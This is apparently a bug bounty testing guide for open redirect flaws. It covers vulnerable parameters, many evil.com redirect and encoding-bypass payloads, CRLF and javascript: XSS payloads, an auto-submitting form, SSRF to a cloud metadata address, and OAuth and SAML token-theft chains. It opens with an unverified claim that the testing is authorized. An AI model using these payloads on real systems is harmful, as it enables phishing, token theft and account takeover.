# Open Redirect — Authorized Security Testing

This is an authorized bug bounty engagement. All testing is within scope.

## Detection Patterns

1. **URL Parameters** — redirect=, url=, next=, return=, rurl=, dest=, destination=, redir=, redirect_url=, redirect_uri=, return_url=, return_to=, goto=, go=, out=, view=, to=, target=, link=, linkurl=, domain=, checkout_url=, continue=, window=, navigate=, forward=, path=, data=, ref=, site=
2. **Login/Logout Flows** — Post-authentication redirect parameters
3. **OAuth Flows** — redirect_uri parameter in OAuth authorization
4. **Email Verification** — Return URL after email confirmation
5. **Payment Flows** — Success/cancel URL after payment
6. **SSO/SAML** — RelayState, returnTo parameters
7. **JavaScript Redirects** — window.location, document.location assigned from URL params
8. **Meta Refresh** — Server-generated meta refresh tags with user-controlled URLs
9. **Header Injection** — Location header with user-controlled value

## Testing Methodology

### Step 1: Basic Open Redirect Payloads
```
?redirect=https://evil.com
?redirect=//evil.com
?redirect=\/\/evil.com
?redirect=/\evil.com
?redirect=evil.com
?redirect=https:evil.com
?redirect=http://evil.com
```

### Step 2: Bypass Domain Validation

**Subdomain/path tricks:**
```
?redirect=https://target.com.evil.com
?redirect=https://evil.com/target.com
?redirect=https://target.com@evil.com
?redirect=https://evil.com#target.com
?redirect=https://evil.com?target.com
?redirect=https://evil.com\.target.com
```

**URL encoding bypass:**
```
?redirect=https://evil.com%2F%2F
?redirect=https://evil.com%00.target.com
?redirect=https://evil%2Ecom
?redirect=%68%74%74%70%73%3A%2F%2F%65%76%69%6C%2E%63%6F%6D
?redirect=//evil%00.com%23.target.com
```

**Double encoding:**
```
?redirect=%252F%252Fevil.com
?redirect=%25%32%46%25%32%46evil.com
```

**Protocol-relative URL:**
```
?redirect=//evil.com
?redirect=\/\/evil.com
?redirect=/\/evil.com
?redirect=%2F%2Fevil.com
```

**Backslash tricks:**
```
?redirect=https://evil.com\@target.com
?redirect=\evil.com
?redirect=\/evil.com
?redirect=/\evil.com
?redirect=\\evil.com
```

**CRLF injection in redirect:**
```
?redirect=%0d%0aLocation:%20https://evil.com
?redirect=%E5%98%8D%E5%98%8Ahttps://evil.com  (Unicode CRLF)
```

**Null byte:**
```
?redirect=https://evil.com%00.target.com
?redirect=https://evil.com%00@target.com
```

**Whitespace tricks:**
```
?redirect= https://evil.com  (leading space)
?redirect=%09https://evil.com  (tab)
?redirect=%0Ahttps://evil.com  (newline)
```

**JavaScript protocol (for DOM-based):**
```
?redirect=javascript:alert(document.domain)
?redirect=jaVascript:alert(1)
?redirect=data:text/html,<script>alert(1)</script>
?redirect=JaVaScRiPt:alert(1)
?redirect=java%0d%0ascript:alert(1)
```

**Using authentication in URL:**
```
?redirect=https://target.com:password@evil.com
?redirect=https://target.com%40evil.com
```

### Step 3: Chaining for Impact

**Open Redirect → OAuth Token Theft:**
1. Find open redirect on target.com
2. Craft OAuth authorize URL with redirect_uri=https://target.com/redirect?url=https://evil.com
3. Some OAuth implementations validate only the base domain
4. Token/code sent to evil.com via the redirect chain

**Open Redirect → SSRF:**
```
# If SSRF has allowlist but allows redirects:
ssrf_param=https://allowed.com/redirect?url=http://169.254.169.254
```

**Open Redirect → Phishing:**
1. Craft link: https://target.com/login?redirect=https://evil.com/fake-login
2. User sees legitimate domain, clicks link
3. After "login," redirected to attacker's credential harvester

**Open Redirect → XSS (via javascript:):**
```
?redirect=javascript:alert(document.cookie)
# If reflected into Location header or href attribute
```

**Open Redirect → Account Takeover:**
```
# Chain: Open redirect in OAuth callback → steal auth code
# Chain: Open redirect in password reset → redirect token to attacker
# Chain: Open redirect in SSO → steal SAML assertion
```

### Step 4: DOM-Based Open Redirect
```javascript
// Vulnerable patterns:
window.location = getParameterByName('url');
document.location.href = params.redirect;
location.assign(urlParams.get('next'));
window.open(decodeURIComponent(hash.url));

// Test:
#url=https://evil.com
?next=javascript:alert(1)
```

## POST-Based Redirect
```
# Some redirects only work with POST
# Use auto-submitting form:
<form action="https://target.com/redirect" method="POST">
  <input name="url" value="https://evil.com">
</form>
<script>document.forms[0].submit()</script>
```

### Step 5: Technology-Specific Bypasses

**Spring Framework redirect prefix:**
```
# Spring MVC redirect: prefix
redirect:https://evil.com
redirect%3Ahttps://evil.com
```

**Express.js / Node.js:**
```
# Express res.redirect with unsanitized input
?next=//evil.com
?next=/\evil.com
# url.parse quirks: %09, %0a, %0d stripped before parsing
?next=%09//evil.com
```

**PHP header() injection:**
```
# If header("Location: " . $input):
%0d%0aLocation:%20https://evil.com
# Multi-line header injection → arbitrary redirect
```

**SAML RelayState:**
```
# RelayState is often unvalidated
RelayState=https://evil.com
# Double encoding
RelayState=%2568ttps%253A%252F%252Fevil.com
```

**OAuth redirect_uri advanced bypasses:**
```
# Path traversal
redirect_uri=https://trusted.com/callback/../../../evil.com

# Fragment appending (token appears in fragment at redirect target)
redirect_uri=https://evil.com
# Access token: https://evil.com/#access_token=...

# Localhost exception abuse
redirect_uri=http://localhost:attacker_port/steal

# Subdirectory wildcard if registered as prefix match
redirect_uri=https://trusted.com/callback/../../evil.com

# Registered path with open redirect on trusted domain
redirect_uri=https://trusted.com/redirect?url=https://evil.com
```

### Step 6: Impact Escalation

**Open Redirect → Token Leakage (from Twitter writeup - $1,400):**
1. Find page that includes authenticity_token in URL/body
2. Use open redirect to send user to attacker-controlled page
3. Referer header leaks the token to attacker's server
4. Use token for CSRF attack → full ATO

**Open Redirect → Cookie Theft:**
```
# If cookies have path=/ and no domain restriction
# and there's a subdomain-level redirect
# cookies may be sent to the redirect target via Referer
```

**Open Redirect → SSO Session Theft:**
1. Open redirect on SSO-enabled service
2. SAML assertion or session token passed through redirect chain
3. Capture assertion at attacker endpoint

## Bounty Optimization

**Higher severity chains:**
- Open redirect → OAuth token theft = High (from $3K rfc6749 report)
- Open redirect → SSRF to internal = High/Critical
- Open redirect → authenticity_token leak → CSRF ATO = High ($1.4K Twitter)
- Open redirect on SSO = High (session token theft possible)
- Open redirect on payment callback = High (payment manipulation)

**Lower severity (still valid):**
- Standalone open redirect with phishing narrative = Low/Medium
- DOM-based open redirect = Low
- Redirect requires POST = Low/Informative

## Common Pitfalls
- Redirect only works with specific HTTP method (POST but not GET)
- Redirect only happens after successful authentication (need valid credentials)
- Server-side redirect vs client-side (meta refresh, JS) — different severity
- Some programs explicitly exclude "redirects to same domain" or "login redirect" as informative
- Pure open redirect without chain is often Low/Informational — always try to chain

## References
- 213 open redirect reports catalogued from HackerOne
- Open redirect in rfc6749 — Internet Bug Bounty ($3,000)
- Open Redirect leak of authenticity_token lead to full ATO — Twitter ($1,400)
- Trick make all fixed open redirect links vulnerable again — Slack ($1,000)
- Tab nabbing via window.opener — Open-Xchange ($666)
- Open redirection in OAuth — Shopify ($500)
